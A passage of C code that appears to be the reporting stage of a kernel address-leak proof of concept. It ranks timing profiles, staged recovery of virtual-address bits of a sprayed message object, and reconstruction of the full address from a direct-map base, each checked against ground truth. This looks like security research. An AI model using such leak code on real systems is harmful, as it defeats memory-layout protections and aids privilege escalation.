                if (prof[s] < dgt) rmin++;
                if (prof[s] > dgt) rmax++;
                double dv = prof[s] - med < 0 ? med - prof[s] : prof[s] - med;
                if (dv > devgt) rdev++;
            }
            fprintf(stderr, "phase2-dbg gt_sub=0x%03x d=%.1f med=%.1f | rank_min=%d rank_max=%d rank_dev=%d /512 | chosen=0x%03x %s\n",
                    gt_sub_d, dgt, med, rmin, rmax, rdev, sub, sub == (int)gt_sub_d ? "OK" : "MISS");
        }
    }
    free(prof);

    report_results(num_candidates, candidate_slots, candidate_subpages,
                   d0, d1, dpm_base, msg0_addr, control_addr, msg0_pagesize);

    // ── upper-bits (band) leak + one-line RESULT summary ──
    const char *pz = msg0_pagesize == (1UL<<30) ? "1G" :
                     msg0_pagesize == (1UL<<21) ? "2M" :
                     msg0_pagesize == (1UL<<12) ? "4K" : "?";
    unsigned long gt_full = msg0_addr & ~0xFFFUL;
    // stage 0:massage / 1:2MB locate(VA[31:21]) / 2:4KB locate(VA[20:12]) / 3:VA[31:12] leaked
    if (num_candidates < 1 || candidate_slots[0] != (int)gt_slot_d) {
        unsigned long partial = num_candidates < 1 ? 0 :
            (((unsigned long)candidate_slots[0] << 21) | ((unsigned long)candidate_subpages[0] << 12)) & 0xFFFFFFFFUL;
        printf("RESULT pagesize=%s stage=1 leaked=0x%08lx gt=0x%012lx\n", pz, partial, gt_full);
    } else if (candidate_subpages[0] != (int)gt_sub_d) {
        unsigned long partial = (((unsigned long)candidate_slots[0] << 21)
                               | ((unsigned long)candidate_subpages[0] << 12)) & 0xFFFFFFFFUL;
        printf("RESULT pagesize=%s stage=2 leaked=0x%08lx gt=0x%012lx\n", pz, partial, gt_full);
    } else {
        // stage 3: VA[31:12] leaked correctly.
        unsigned long partial = (((unsigned long)candidate_slots[0] << 21)
                               | ((unsigned long)candidate_subpages[0] << 12)) & 0xFFFFFFFFUL;
        if (g_base_given) {
            // DPM base known -> band leak -> reconstruct full -> compare with GT
            int band = leak_band(q0, partial);
            unsigned long full = g_base + (unsigned long)(band < 0 ? 0 : band) * BAND_GB4 + partial;
            printf("RESULT pagesize=%s stage=3 leaked=0x%012lx gt=0x%012lx %s\n",
                   pz, full, gt_full, (full == gt_full) ? "MATCH" : "MISMATCH");
        } else {
            // no DPM base -> report leaked VA[31:12] only (upper bits unknown)
            printf("RESULT pagesize=%s stage=3 leaked=0x%08lx gt=0x%012lx DPM base=???\n",
                   pz, partial, gt_full);
        }
    }

    cleanup_queues();
    return 0;
}
